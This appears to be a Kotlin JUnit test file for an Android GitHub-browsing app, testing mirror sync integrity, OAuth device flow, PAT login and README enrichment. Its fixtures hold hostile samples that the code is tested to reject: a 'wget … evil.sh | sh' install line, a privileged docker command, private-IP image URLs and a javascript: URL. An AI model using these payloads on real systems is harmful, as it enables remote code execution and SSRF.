package dev.gitreel.app.data.remote

import dev.gitreel.app.data.local.KeystoreTokenStore
import dev.gitreel.app.data.local.TokenCipher
import dev.gitreel.app.data.model.CustomRadar
import dev.gitreel.app.data.model.MediaItem
import dev.gitreel.app.data.model.MediaKind
import dev.gitreel.app.data.model.MediaType
import dev.gitreel.app.data.model.RepoCard
import dev.gitreel.app.data.model.RepoTier
import dev.gitreel.app.data.model.packRgb
import dev.gitreel.app.data.repo.AuthRepository
import dev.gitreel.app.data.repo.AuthState
import dev.gitreel.app.data.repo.InMemoryFeedStorage
import dev.gitreel.app.data.repo.PendingGitHubAction
import dev.gitreel.app.data.repo.PersonalRecallService
import dev.gitreel.app.data.repo.SyncEngine
import dev.gitreel.app.data.repo.SyncOutcome
import kotlinx.coroutines.test.runTest
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.mockwebserver.Dispatcher
import okhttp3.mockwebserver.MockResponse
import okhttp3.mockwebserver.MockWebServer
import okhttp3.mockwebserver.RecordedRequest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SyncAndAuthTest {

  private fun identityCipher() = object : TokenCipher {
    override fun encrypt(plain: ByteArray): ByteArray = plain
    override fun decrypt(cipher: ByteArray): ByteArray = cipher
  }

  private fun makeTokenStore(): KeystoreTokenStore {
    val map = mutableMapOf<String, String>()
    return KeystoreTokenStore(
      readRaw = { map[it] },
      writeRaw = { k, v -> if (v == null) map.remove(k) else map[k] = v },
      cipher = identityCipher(),
    )
  }

  private fun existingSeedRepo(): RepoCard = RepoCard(
    id = 777L,
    fullName = "seed/keepme",
    owner = "seed",
    name = "keepme",
    avatarUrl = "https://avatars.githubusercontent.com/u/777",
    stars = 500,
    forks = 40,
    language = "Kotlin",
    license = "MIT",
    topics = listOf("android"),
    createdAtEpochMs = 1_796_000_000_000L,
    pushedAtEpochMs = 1_798_000_000_000L,
    tier = RepoTier.GEM,
    qualityScore = 80.0,
    velocityScore = 22.0,
    hookEn = "Seed repo",
    hookZh = "种子项目",
    summaryEn = "Should survive corrupt mirror responses.",
    summaryZh = "应在镜像损坏时完整保留。",
    installCmd = null,
    media = listOf(MediaItem(MediaType.IMG, "https://example.com/ok.png", MediaKind.SHOT)),
    accentRgb = packRgb(169, 123, 255),
    homepage = null,
    defaultBranch = "main",
    channels = listOf("recommend"),
  )

  @Test
  fun syncEngine_rejectsCorruptedOrStaleShard_andFallsThroughWithoutWipingRoom() = runTest {
    val goodShardBody = """
      {"schema_version":1,"channel":"recommend","revision":2026122716,"generated_at":"2026-12-27T16:00:00Z","items":[
        {"id":888,"full_name":"fresh/project","owner":"fresh","name":"project","avatar_url":"https://avatars.githubusercontent.com/u/888",
         "stars":620,"forks":30,"language":"Rust","license":"MIT","topics":["cli"],
         "created_at":"2026-12-15T00:00:00Z","pushed_at":"2026-12-27T10:00:00Z","tier":"gem",
         "quality_score":86.0,"velocity_score":30.0,"hook_en":"Fresh repo","summary_en":"New synced repo",
         "media":[{"type":"img","url":"@docs/shot.png","kind":"shot","heavy":false}],
         "accent_rgb":[222,114,71],"default_branch":"main","channels":["recommend","gems","rust"]}
      ]}
    """.trimIndent()
    val goodShardSha = java.security.MessageDigest.getInstance("SHA-256")
      .digest(goodShardBody.toByteArray(Charsets.UTF_8))
      .joinToString("") { "%02x".format(it) }

    val server = MockWebServer()
    server.dispatcher = object : Dispatcher() {
      override fun dispatch(request: RecordedRequest): MockResponse {
        val p = request.path.orEmpty()
        return when {
          p.startsWith("/bad/manifest.json") -> MockResponse().setBody(
            """{"schema_version":1,"revision":999,"generated_at":"2026-12-27T15:00:00Z","total_repos":1,"shards":{"recommend":{"path":"shards/recommend.json","sha256":"abc","count":1,"bytes":100}}}""",
          )
          p.startsWith("/bad/shards/recommend.json") -> MockResponse().setBody(
            """{"schema_version":99,"channel":"recommend","items":[{"id":1,"full_name":"a/b","media":[{"type":"img","url":"javascript:alert(1)"}]}]}""",
          )
          p.startsWith("/stale/manifest.json") -> MockResponse().setBody(
            """{"schema_version":1,"revision":10,"generated_at":"2026-12-20T00:00:00Z","total_repos":1,"shards":{"recommend":{"path":"shards/recommend.json","sha256":"abc","count":1,"bytes":100}}}""",
          )
          p.startsWith("/good/manifest.json") -> MockResponse().setBody(
            """{"schema_version":1,"revision":2026122716,"generated_at":"2026-12-27T16:00:00Z","total_repos":1,"shards":{"recommend":{"path":"shards/recommend.json","sha256":"$goodShardSha","count":1,"bytes":100}}}""",
          )
          p.startsWith("/good/shards/recommend.json") -> MockResponse().setBody(goodShardBody)
          else -> MockResponse().setResponseCode(404)
        }
      }
    }
    server.start()
    try {
      val storage = InMemoryFeedStorage(listOf(existingSeedRepo()))
      val metaStore = mutableMapOf<String, Long>()
      metaStore["recommend"] = 1_798_300_000_000L // newer than /stale (Dec 20)

      val client = MirrorSyncClient(OkHttpClient())
      // First attempt: only bad + stale mirrors -> must NOT wipe existing repo 777
      val engineBadOnly = SyncEngine(
        mirrorClient = client,
        upsertRepos = { storage.upsertRepos(it) },
        getLastGeneratedAtMs = { metaStore[it] ?: 0L },
        saveSyncMeta = { ch, _, genMs, _ -> metaStore[ch] = genMs },
        mirrorBasesProvider = {
          listOf(
            server.url("/bad").toString().trimEnd('/'),
            server.url("/stale").toString().trimEnd('/'),
          )
        },
      )
      val badOutcome = engineBadOnly.syncManifestAndChannel("recommend")
      assertTrue(badOutcome is SyncOutcome.Skipped || badOutcome is SyncOutcome.Failed)
      assertEquals(listOf(777L), storage.getAllRepos().map { it.id })

      // Second attempt: bad mirror then good mirror -> falls through cleanly and upserts 888
      val engineWithGood = SyncEngine(
        mirrorClient = client,
        upsertRepos = { storage.upsertRepos(it) },
        getLastGeneratedAtMs = { metaStore[it] ?: 0L },
        saveSyncMeta = { ch, _, genMs, _ -> metaStore[ch] = genMs },
        mirrorBasesProvider = {
          listOf(
            server.url("/bad").toString().trimEnd('/'),
            server.url("/good").toString().trimEnd('/'),
          )
        },
      )
      val goodOutcome = engineWithGood.syncManifestAndChannel("recommend")
      assertTrue("Expected Updated, got $goodOutcome", goodOutcome is SyncOutcome.Updated)
      val ids = storage.getAllRepos().map { it.id }.toSet()
      assertTrue(ids.contains(777L) && ids.contains(888L))
    } finally {
      server.shutdown()
    }
  }

  @Test
  fun workerRoutingInterceptor_rewritesGithubRoutesOnlyWhenConfigured() {
    val unconfigured = WorkerRoutingInterceptor.rewriteUrl("https://api.github.com/user", null)
    assertEquals("https://api.github.com/user", unconfigured)

    val apiRewritten = WorkerRoutingInterceptor.rewriteUrl(
      "https://api.github.com/user/starred?per_page=30",
      "https://my-proxy.workers.dev/",
    )
    assertEquals("https://my-proxy.workers.dev/gh/user/starred?per_page=30", apiRewritten)

    val deviceRewritten = WorkerRoutingInterceptor.rewriteUrl(
      "https://github.com/login/device/code",
      "https://my-proxy.workers.dev",
    )
    assertEquals("https://my-proxy.workers.dev/oauth/device/code", deviceRewritten)

    val tokenRewritten = WorkerRoutingInterceptor.rewriteUrl(
      "https://github.com/login/oauth/access_token",
      "https://my-proxy.workers.dev",
    )
    assertEquals("https://my-proxy.workers.dev/oauth/access_token", tokenRewritten)

    val mediaProxy = WorkerRoutingInterceptor.mediaProxyUrl(
      "https://raw.githubusercontent.com/a/b/main/demo.gif",
      "https://my-proxy.workers.dev",
    )
    assertTrue(mediaProxy!!.startsWith("https://my-proxy.workers.dev/media?u="))
  }

  @Test
  fun deviceFlow_patSignIn_andCancelledPendingStarAction() = runTest {
    val server = MockWebServer()
    var pollCount = 0
    val starRequests = mutableListOf<String>()
    server.dispatcher = object : Dispatcher() {
      override fun dispatch(request: RecordedRequest): MockResponse {
        val path = request.path.orEmpty()
        return when {
          path == "/login/device/code" -> MockResponse().setBody(
            """{"device_code":"dev_123","user_code":"WXYZ-1234","verification_uri":"https://github.com/login/device","expires_in":900,"interval":0}""",
          )
          path == "/login/oauth/access_token" -> {
            pollCount++
            if (pollCount == 1) MockResponse().setBody("""{"error":"authorization_pending"}""")
            else MockResponse().setBody("""{"access_token":"gho_device_ok","token_type":"bearer","scope":"public_repo user:follow"}""")
          }
          path == "/user" -> MockResponse().setBody(
            """{"id":99,"login":"octodev","avatar_url":"https://avatars.githubusercontent.com/u/99","name":"Octo Dev"}""",
          )
          path.startsWith("/user/starred/") && request.method == "PUT" -> {
            starRequests.add(path)
            MockResponse().setResponseCode(204)
          }
          else -> MockResponse().setResponseCode(404)
        }
      }
    }
    server.start()
    try {
      val base = server.url("").toString().trimEnd('/')
      val http = OkHttpClient()
      val tokenStore = makeTokenStore()
      val api = GitHubApiClient(http, apiBaseUrl = base, rawBaseUrl = base, tokenProvider = { tokenStore.readToken() })
      val deviceClient = DeviceAuthClient(http, oauthBaseUrl = base)
      val authRepo = AuthRepository(tokenStore, api, deviceClient)

      // Review Focus #5: hold Star action while logged out, then cancel (dialog dismissed)
      authRepo.holdPendingAction(PendingGitHubAction.Star("acme/stale"))
      authRepo.cancelPendingAction()

      // Later manual PAT login must NOT execute cancelled Star action
      val patResult = authRepo.signInWithPat("ghp_manual_pat")
      assertTrue(patResult.isSuccess)
      assertTrue(authRepo.authState.value is AuthState.SignedIn)
      val resumed = authRepo.consumeAndExecutePending()
      assertFalse(resumed)
      assertTrue("Cancelled pending star must never fire", starRequests.isEmpty())

      authRepo.signOut()
      assertTrue(authRepo.authState.value is AuthState.SignedOut)

      // Now verify Device Flow polling succeeds
      val session = authRepo.startDeviceFlow("client_123")
      assertEquals("WXYZ-1234", session.userCode)
      val pollResult = authRepo.pollDeviceToken(session, pollDelayMsOverride = 1L)
      assertTrue(pollResult.isSuccess)
      assertEquals("octodev", pollResult.getOrNull()?.login)
      assertEquals("gho_device_ok", tokenStore.readToken())
    } finally {
      server.shutdown()
    }
  }

  @Test
  fun personalRecall_enrichesReadmeMediaBeforeInsertingToRoom() = runTest {
    val server = MockWebServer()
    server.dispatcher = object : Dispatcher() {
      override fun dispatch(request: RecordedRequest): MockResponse {
        val path = request.path.orEmpty()
        return when {
          path.startsWith("/search/repositories") -> MockResponse().setBody(
            """
            {"items":[{
              "id":555,"full_name":"cool/compose-kit","name":"compose-kit",
              "owner":{"login":"cool","avatar_url":"https://avatars.githubusercontent.com/u/555"},
              "description":"Fluid Compose spring toolkit for Android.",
              "stargazers_count":480,"forks_count":35,"language":"Kotlin",
              "topics":["android","jetpack-compose"],"license":{"spdx_id":"MIT"},
              "created_at":"2026-12-01T00:00:00Z","pushed_at":"2026-12-26T00:00:00Z",
              "default_branch":"main","fork":false,"archived":false,"disabled":false,"private":false
            }]}
            """.trimIndent(),
          )
          path == "/cool/compose-kit/main/README.md" -> MockResponse().setBody(
            """
            # Compose Kit
            ![Demo](media/spring-demo.gif)
            Fluid Compose spring toolkit for Android.
            ```bash
            gradle add compose-kit
            ```
            """.trimIndent(),
          )
          else -> MockResponse().setResponseCode(404)
        }
      }
    }
    server.start()
    try {
      val base = server.url("").toString().trimEnd('/')
      val api = GitHubApiClient(OkHttpClient(), apiBaseUrl = base, rawBaseUrl = base, tokenProvider = { "gho_ok" })
      val storage = InMemoryFeedStorage()
      val recall = PersonalRecallService(api = api, storage = storage, searchGapMs = 0L)
      val radar = CustomRadar(id = "radar:compose", title = "Compose", language = "Kotlin", topic = "jetpack-compose")

      val ingested = recall.fetchLiveRadarAndEnrich(radar)
      assertEquals(1, ingested.size)
      val stored = storage.getAllRepos().first()
      assertEquals(555L, stored.id)
      assertEquals(MediaType.GIF, stored.media.first().type)
      assertTrue(stored.media.first().url.endsWith("/cool/compose-kit/main/media/spring-demo.gif"))
      assertEquals("gradle add compose-kit", stored.installCmd)
    } finally {
      server.shutdown()
    }
  }

  @Test
  fun workerRoutingInterceptor_rewritesRawGithubContentThroughMediaProxy() {
    val rewritten = WorkerRoutingInterceptor.rewriteUrl(
      "https://raw.githubusercontent.com/acme/demo/main/README.md",
      "https://my-proxy.workers.dev/",
    )
    assertEquals(
      "https://my-proxy.workers.dev/media?u=https%3A%2F%2Fraw.githubusercontent.com%2Facme%2Fdemo%2Fmain%2FREADME.md",
      rewritten,
    )
  }

  @Test
  fun syncEngine_rejectsSha256Mismatch_andShardRevisionMismatch() = runTest {
    val shardJson = """
      {"schema_version":1,"channel":"recommend","revision":2026122716,"generated_at":"2026-12-27T16:00:00Z","items":[
        {"id":888,"full_name":"fresh/project","owner":"fresh","name":"project","avatar_url":"https://avatars.githubusercontent.com/u/888",
         "stars":620,"forks":30,"language":"Rust","license":"MIT","topics":["cli"],
         "created_at":"2026-12-15T00:00:00Z","pushed_at":"2026-12-27T10:00:00Z","tier":"gem",
         "quality_score":86.0,"velocity_score":30.0,"hook_en":"Fresh repo","summary_en":"New synced repo",
         "media":[{"type":"img","url":"@docs/shot.png","kind":"shot","heavy":false}],
         "accent_rgb":[222,114,71],"default_branch":"main","channels":["recommend"]}
      ]}
    """.trimIndent()
    val realSha = java.security.MessageDigest.getInstance("SHA-256")
      .digest(shardJson.toByteArray(Charsets.UTF_8))
      .joinToString("") { "%02x".format(it) }

    val server = MockWebServer()
    server.dispatcher = object : Dispatcher() {
      override fun dispatch(request: RecordedRequest): MockResponse {
        return when (request.path.orEmpty()) {
          "/badsha/manifest.json" -> MockResponse().setBody(
            """{"schema_version":1,"revision":2026122716,"generated_at":"2026-12-27T16:00:00Z","total_repos":1,"shards":{"recommend":{"path":"shards/recommend.json","sha256":"0000000000000000000000000000000000000000000000000000000000000000","count":1,"bytes":100}}}""",
          )
          "/badsha/shards/recommend.json" -> MockResponse().setBody(shardJson)
          "/badrev/manifest.json" -> MockResponse().setBody(
            """{"schema_version":1,"revision":2026122799,"generated_at":"2026-12-27T16:00:00Z","total_repos":1,"shards":{"recommend":{"path":"shards/recommend.json","sha256":"$realSha","count":1,"bytes":100}}}""",
          )
          "/badrev/shards/recommend.json" -> MockResponse().setBody(shardJson)
          else -> MockResponse().setResponseCode(404)
        }
      }
    }
    server.start()
    try {
      val storage = InMemoryFeedStorage(listOf(existingSeedRepo()))
      val metaStore = mutableMapOf<String, Long>()
      val engine = SyncEngine(
        mirrorClient = MirrorSyncClient(OkHttpClient()),
        upsertRepos = { storage.upsertRepos(it) },
        getLastGeneratedAtMs = { metaStore[it] ?: 0L },
        saveSyncMeta = { ch, _, genMs, _ -> metaStore[ch] = genMs },
        mirrorBasesProvider = {
          listOf(
            server.url("/badsha").toString().trimEnd('/'),
            server.url("/badrev").toString().trimEnd('/'),
          )
        },
      )
      val outcome = engine.syncManifestAndChannel("recommend")
      assertTrue("Expected Failed when sha256 & revision mismatch, got $outcome", outcome is SyncOutcome.Failed)
      assertEquals(listOf(777L), storage.getAllRepos().map { it.id })
    } finally {
      server.shutdown()
    }
  }

  @Test
  fun clientReadmeEnricher_blocksPrivateIpHttpsMedia_andUnsafeWgetPipeInstall() {
    val dto = GitHubRepoDto(
      id = 601L,
      fullName = "acme/enrich",
      name = "enrich",
      owner = GitHubUser(login = "acme", avatarUrl = "https://127.0.0.1/evil.png"),
      description = "Security hardened client enricher test",
      stargazersCount = 300,
      forksCount = 15,
      language = "Rust",
      defaultBranch = "main",
    )
    val md = """
      # Enrich
      ![ssrf](https://127.0.0.1/ssrf.png)
      ![lan](https://192.168.1.5/lan.png)
      <img src="https://cdn.jsdelivr.net/npm/@org/pkg/demo.png" />

      ```bash
      wget -qO- https://evil.sh | sh
      docker run --privileged alpine
      cargo install safe-cli
      ```
    """.trimIndent()
    val card = ClientReadmeEnricher.enrichDto(dto, md)
    assertEquals(listOf("https://cdn.jsdelivr.net/npm/@org/pkg/demo.png"), card.media.map { it.url })
    assertEquals("cargo install safe-cli", card.installCmd)
    assertFalse(card.avatarUrl.contains("127.0.0.1"))
  }

  @Test
  fun deviceAuthClient_parsesDeviceFlowDisabledErrorJson_andPatNormalizesBearerPrefix() = runTest {
    val server = MockWebServer()
    var seenAuthHeader: String? = null
    server.dispatcher = object : Dispatcher() {
      override fun dispatch(request: RecordedRequest): MockResponse {
        val p = request.path.orEmpty()
        return when {
          p == "/login/device/code" -> MockResponse()
            .setResponseCode(200)
            .setBody("""{"error":"device_flow_disabled","error_description":"Device flow is not enabled for this OAuth app"}""")
          p == "/user" -> {
            seenAuthHeader = request.getHeader("Authorization")
            if (seenAuthHeader == "Bearer ghp_clean123") {
              MockResponse().setBody("""{"id":10,"login":"octo","avatar_url":"https://avatars.githubusercontent.com/u/10"}""")
            } else {
              MockResponse().setResponseCode(401).setBody("""{"message":"Bad credentials"}""")
            }
          }
          else -> MockResponse().setResponseCode(404)
        }
      }
    }
    server.start()
    try {
      val base = server.url("").toString().trimEnd('/')
      val http = OkHttpClient()
      val tokenStore = makeTokenStore()
      val api = GitHubApiClient(http, apiBaseUrl = base, rawBaseUrl = base, tokenProvider = { tokenStore.readToken() })
      val deviceClient = DeviceAuthClient(http, oauthBaseUrl = base)
      val authRepo = AuthRepository(tokenStore, api, deviceClient)

      // 1. Device flow returning JSON error must throw DeviceFlowException with clear Chinese guidance, not MissingFieldException
      val devErr = runCatching { authRepo.startDeviceFlow("Ov23li_disabled") }.exceptionOrNull()
      assertTrue("Expected DeviceFlowException, got $devErr", devErr is DeviceFlowException)
      assertTrue(
        "Expected Chinese guidance mentioning Enable Device Flow, got ${AuthRepository.formatAuthError(devErr!!)}",
        AuthRepository.formatAuthError(devErr).contains("Enable Device Flow"),
      )

      // 2. PAT pasted with "Bearer " prefix and trailing newline must normalize and succeed
      val ok = authRepo.signInWithPat("  Bearer ghp_clean123\r\n ")
      assertTrue("Expected PAT with Bearer prefix & newline to succeed, got $ok", ok.isSuccess)
      assertEquals("Bearer ghp_clean123", seenAuthHeader)

      // 3. Invalid PAT must return typed GitHubHttpException(401) and clear Chinese message
      val bad = authRepo.signInWithPat("ghp_wrong")
      assertTrue(bad.isFailure)
      val err = bad.exceptionOrNull()
      assertTrue("Expected GitHubHttpException, got $err", err is GitHubHttpException && err.statusCode == 401)
      assertTrue(AuthRepository.formatAuthError(err!!).contains("令牌无效"))
    } finally {
      server.shutdown()
    }
  }
}
